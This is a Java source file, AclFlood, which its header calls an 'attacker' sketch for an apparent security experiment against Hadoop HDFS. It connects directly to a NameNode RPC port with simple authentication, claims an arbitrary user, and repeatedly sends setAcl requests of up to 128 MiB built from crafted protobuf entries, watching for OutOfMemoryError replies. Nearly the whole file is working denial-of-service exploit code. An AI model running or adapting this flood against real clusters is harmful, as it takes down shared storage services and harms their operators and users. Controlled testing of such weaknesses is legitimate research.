import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;

/**
 * B40 (OC-127) attacker, design §2.5. SKETCH written at stage 1 (2026-12-11): not compiled, not run; stage 2
 * compiles it with `javac -cp "$(hadoop classpath)"` and checks it in R0 before any counted run.
 *
 * Plain java.net.Socket, no Hadoop Client (shape of U6's PipeList.java): per connection the header
 * (hrpc, 9, 0, 0 = auth NONE), a connection-context frame claiming --user, then call frames for
 * ClientProtocol.<method> (setAcl by default) whose request body is built ONCE and shared read-only by all
 * connections, so the client holds about one frame (<= 128 MiB) whatever --conns is.
 *
 * Request body shapes (--shape), field 1 = src, field 2 = repeated AclEntryProto aclSpec (acl.proto:99-102):
 *   A   valid minimal entries, 8 wire bytes each: 12 06 | 08 T 10 S 18 P   (T=USER 0, S=ACCESS 0, P=READ_EXECUTE 5)
 *   U   as A plus one unknown varint field 5 (=1) per entry, 10 bytes:    12 08 | 08 T 10 S 18 P 28 01
 *   CA  matched control: 4 legal entries (user::rwx, user:alice:r-x, group::r-x, other::r-x) and one
 *       unknown length-delimited field 15 (tag 7A) filled with 'x' so the frame has the same length as A's
 * --pattern sorted (all entries equal; default) | alternate (scope ACCESS/DEFAULT alternating; R0(c) only).
 * --n: entries (A/U); default = the largest n whose frame fits --frame-max (default 134217728 =
 *   ipc.maximum.data.length). The 4-byte frame length counts everything after it (Server.java:2538-2544).
 *
 * Each connection: one outstanding call at a time (send frame, read the reply, log, --gap ms, next), so
 * N connections hold at most N frames on the server (no call-queue build-up; design §2.5).
 * Stops a connection after --calls calls, after --after-oom more calls once any reply carried
 * java.lang.OutOfMemoryError, at --duration s, or on a connection error (NameNode gone).
 * Output: one JSON line per event on stdout (epoch ms in "t").
 */
public class AclFlood {
  static final PrintStream out = System.out;
  static synchronized void log(String ev, String kv) {
    out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    out.flush();
  }
  static String js(String s) {
    if (s == null) return "";
    s = s.replace("\\", "\\\\").replace("\"", "'").replaceAll("[\\x00-\\x1f]", " ");
    return s.length() > 300 ? s.substring(0, 300) : s;
  }
  static int vlen(long v) { int l = 1; while ((v & ~0x7FL) != 0) { v >>>= 7; l++; } return l; }
  static int putVarint(byte[] b, int p, long v) {
    while ((v & ~0x7FL) != 0) { b[p++] = (byte) ((v & 0x7F) | 0x80); v >>>= 7; }
    b[p++] = (byte) v; return p;
  }
  static byte[] delimited(org.apache.hadoop.thirdparty.protobuf.Message m) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream(); m.writeDelimitedTo(b); return b.toByteArray();
  }

  /** The delimited request (varint length + body) for the shape; n entries (A/U) or filler sized to total. */
  static byte[] buildRequest(String shape, String pattern, String src, int n, int fillTo) {
    byte[] s = src.getBytes(java.nio.charset.StandardCharsets.UTF_8);
    int srcField = 1 + vlen(s.length) + s.length;
    long bodyLen;
    int eb = shape.equals("U") ? 10 : 8;
    byte[][] legal = null; int filler = 0;
    if (shape.equals("CA")) {
      legal = new byte[][] { entry(0, 0, 7, null), entry(0, 0, 5, "alice"), entry(1, 0, 5, null), entry(3, 0, 5, null) };
      int lb = 0; for (byte[] e : legal) lb += e.length;
      // fillTo = wanted body length (A's); filler field = tag(1) + vlen(len) + len
      int rest = fillTo - srcField - lb;
      filler = rest - 1 - vlen(rest);
      while (1 + vlen(filler) + filler < rest) filler++;
      while (1 + vlen(filler) + filler > rest) filler--;
      bodyLen = srcField + lb + 1 + vlen(filler) + filler;
    } else {
      bodyLen = srcField + (long) n * eb;
    }
    if (bodyLen > Integer.MAX_VALUE - 16) throw new IllegalArgumentException("too large");
    byte[] r = new byte[vlen(bodyLen) + (int) bodyLen];
    int p = putVarint(r, 0, bodyLen);
    r[p++] = 0x0A; p = putVarint(r, p, s.length); System.arraycopy(s, 0, r, p, s.length); p += s.length;
    if (shape.equals("CA")) {
      for (byte[] e : legal) { System.arraycopy(e, 0, r, p, e.length); p += e.length; }
      r[p++] = 0x7A; p = putVarint(r, p, filler); Arrays.fill(r, p, p + filler, (byte) 'x'); p += filler;
    } else {
      for (int i = 0; i < n; i++) {
        int scope = pattern.equals("alternate") ? (i & 1) : 0;
        r[p++] = 0x12; r[p++] = (byte) (eb - 2);
        r[p++] = 0x08; r[p++] = 0;            // type USER
        r[p++] = 0x10; r[p++] = (byte) scope; // scope ACCESS (or DEFAULT)
        r[p++] = 0x18; r[p++] = 5;            // permissions READ_EXECUTE
        if (eb == 10) { r[p++] = 0x28; r[p++] = 1; } // unknown field 5, varint 1
      }
    }
    if (p != r.length) throw new IllegalStateException("built " + p + " of " + r.length);
    return r;
  }
  static byte[] entry(int type, int scope, int perm, String name) {
    byte[] nm = name == null ? new byte[0] : name.getBytes(java.nio.charset.StandardCharsets.UTF_8);
    int len = 6 + (name == null ? 0 : 1 + vlen(nm.length) + nm.length);
    byte[] e = new byte[1 + vlen(len) + len]; int p = 0;
    e[p++] = 0x12; p = putVarint(e, p, len);
    e[p++] = 0x08; e[p++] = (byte) type; e[p++] = 0x10; e[p++] = (byte) scope; e[p++] = 0x18; e[p++] = (byte) perm;
    if (name != null) { e[p++] = 0x22; p = putVarint(e, p, nm.length); System.arraycopy(nm, 0, e, p, nm.length); }
    return e;
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) o.put(a[i].substring(2), a[++i]);
    final String host = o.getOrDefault("host", "localhost"); final int port = Integer.parseInt(o.getOrDefault("port", "8020"));
    final String user = o.getOrDefault("user", "mallory"); final String path = o.getOrDefault("path", "/user/mallory");
    final String method = o.getOrDefault("method", "setAcl"); final String shape = o.getOrDefault("shape", "A");
    final String pattern = o.getOrDefault("pattern", "sorted");
    final long frameMax = Long.parseLong(o.getOrDefault("frame-max", "134217728"));
    final int conns = Integer.parseInt(o.getOrDefault("conns", "1")); final int calls = Integer.parseInt(o.getOrDefault("calls", "10"));
    final long gap = Long.parseLong(o.getOrDefault("gap", "0")); final int afterOom = Integer.parseInt(o.getOrDefault("after-oom", "5"));
    final long duration = Long.parseLong(o.getOrDefault("duration", "300"));
    final long stagger = Long.parseLong(o.getOrDefault("stagger", "0")); // ms between connection starts
    final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";

    byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
    final ByteString clientId = ByteString.copyFrom(cid);
    final byte[] rh = delimited(RequestHeaderProto.newBuilder().setMethodName(method)
        .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build());
    // header length with the largest call id used, to size n so every frame fits frameMax
    final int hdrMax = delimited(callHeader(clientId, Integer.MAX_VALUE)).length;
    int eb = shape.equals("U") ? 10 : 8;
    byte[] s = path.getBytes(java.nio.charset.StandardCharsets.UTF_8);
    int srcField = 1 + vlen(s.length) + s.length;
    long room = frameMax - hdrMax - rh.length - 5 - srcField;
    int n = o.containsKey("n") ? Integer.parseInt(o.get("n")) : (int) (room / eb);
    int fillTo = srcField + (int) (room / 8) * 8;   // CA: same body length as shape A at this frame-max
    final byte[] req = buildRequest(shape, pattern, path, n, fillTo);
    final long frameLen = hdrMax + rh.length + req.length;
    if (frameLen > frameMax) throw new IllegalStateException("frame " + frameLen + " > " + frameMax);
    log("start", "\"host\":\"" + host + "\",\"port\":" + port + ",\"user\":\"" + user + "\",\"path\":\"" + path
        + "\",\"method\":\"" + method + "\",\"shape\":\"" + shape + "\",\"pattern\":\"" + pattern + "\",\"n\":"
        + (shape.equals("CA") ? 4 : n) + ",\"request_bytes\":" + req.length + ",\"frame_bytes_max\":" + frameLen
        + ",\"conns\":" + conns + ",\"calls\":" + calls + ",\"heap_max\":" + Runtime.getRuntime().maxMemory());

    final AtomicBoolean oomSeen = new AtomicBoolean(false);
    final AtomicInteger callSeq = new AtomicInteger(0), live = new AtomicInteger(conns);
    final long deadline = System.currentTimeMillis() + duration * 1000;
    List<Thread> ts = new ArrayList<>();
    for (int c = 0; c < conns; c++) {
      final int ci = c;
      Thread t = new Thread(() -> {
        int callId = 0, sinceOom = -1;
        try (Socket sk = new Socket()) {
          sk.connect(new InetSocketAddress(host, port), 10000);
          sk.setSoTimeout(600000);
          OutputStream os = new BufferedOutputStream(sk.getOutputStream(), 1 << 16);
          DataInputStream in = new DataInputStream(new BufferedInputStream(sk.getInputStream(), 1 << 16));
          os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
          byte[] ctxH = delimited(callHeaderCtx(clientId));
          byte[] ctxB = delimited(IpcConnectionContextProto.newBuilder().setProtocol(proto)
              .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build());
          DataOutputStream dos = new DataOutputStream(os);
          dos.writeInt(ctxH.length + ctxB.length); dos.write(ctxH); dos.write(ctxB); dos.flush();
          log("conn", "\"c\":" + ci + ",\"lport\":" + sk.getLocalPort());
          for (int i = 0; i < calls && System.currentTimeMillis() < deadline; i++) {
            byte[] h = delimited(callHeader(clientId, callId));
            long t0 = System.currentTimeMillis();
            dos.writeInt(h.length + rh.length + req.length); dos.write(h); dos.write(rh); dos.write(req); dos.flush();
            long t1 = System.currentTimeMillis();
            int len = in.readInt(); byte[] body = new byte[len]; in.readFully(body);
            long t2 = System.currentTimeMillis();
            RpcResponseHeaderProto rhp = RpcResponseHeaderProto.parseDelimitedFrom(new ByteArrayInputStream(body));
            String cls = rhp.hasExceptionClassName() ? rhp.getExceptionClassName() : "";
            String msg = rhp.hasErrorMsg() ? rhp.getErrorMsg() : "";
            boolean oom = cls.contains("OutOfMemoryError") || msg.contains("OutOfMemoryError");
            if (oom && oomSeen.compareAndSet(false, true)) log("first_oom", "\"c\":" + ci + ",\"call\":" + callId + ",\"seq\":" + callSeq.get());
            log("reply", "\"c\":" + ci + ",\"call\":" + callId + ",\"seq\":" + callSeq.incrementAndGet() + ",\"send_ms\":" + (t1 - t0)
                + ",\"wait_ms\":" + (t2 - t1) + ",\"status\":\"" + rhp.getStatus() + "\",\"cls\":\"" + js(cls) + "\",\"msg\":\"" + js(msg) + "\"");
            callId++;
            if (oomSeen.get()) { sinceOom++; if (sinceOom >= afterOom) break; }
            if (gap > 0) Thread.sleep(gap);
          }
          log("conn_done", "\"c\":" + ci + ",\"calls\":" + callId);
        } catch (Throwable e) {
          log("conn_error", "\"c\":" + ci + ",\"calls\":" + callId + ",\"err\":\"" + js(e.getClass().getName() + ": " + e.getMessage()) + "\"");
        } finally { live.decrementAndGet(); }
      });
      t.setDaemon(true); t.start(); ts.add(t);
      if (stagger > 0) Thread.sleep(stagger);
    }
    for (Thread t : ts) t.join();
    log("end", "\"replies\":" + callSeq.get() + ",\"oom_seen\":" + oomSeen.get());
    System.exit(0);
  }

  static RpcRequestHeaderProto callHeader(ByteString clientId, int callId) {
    return RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId).setClientId(clientId)
        .setRetryCount(-1).build();
  }
  static RpcRequestHeaderProto callHeaderCtx(ByteString clientId) {
    return RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(clientId)
        .setRetryCount(-1).build();
  }
}
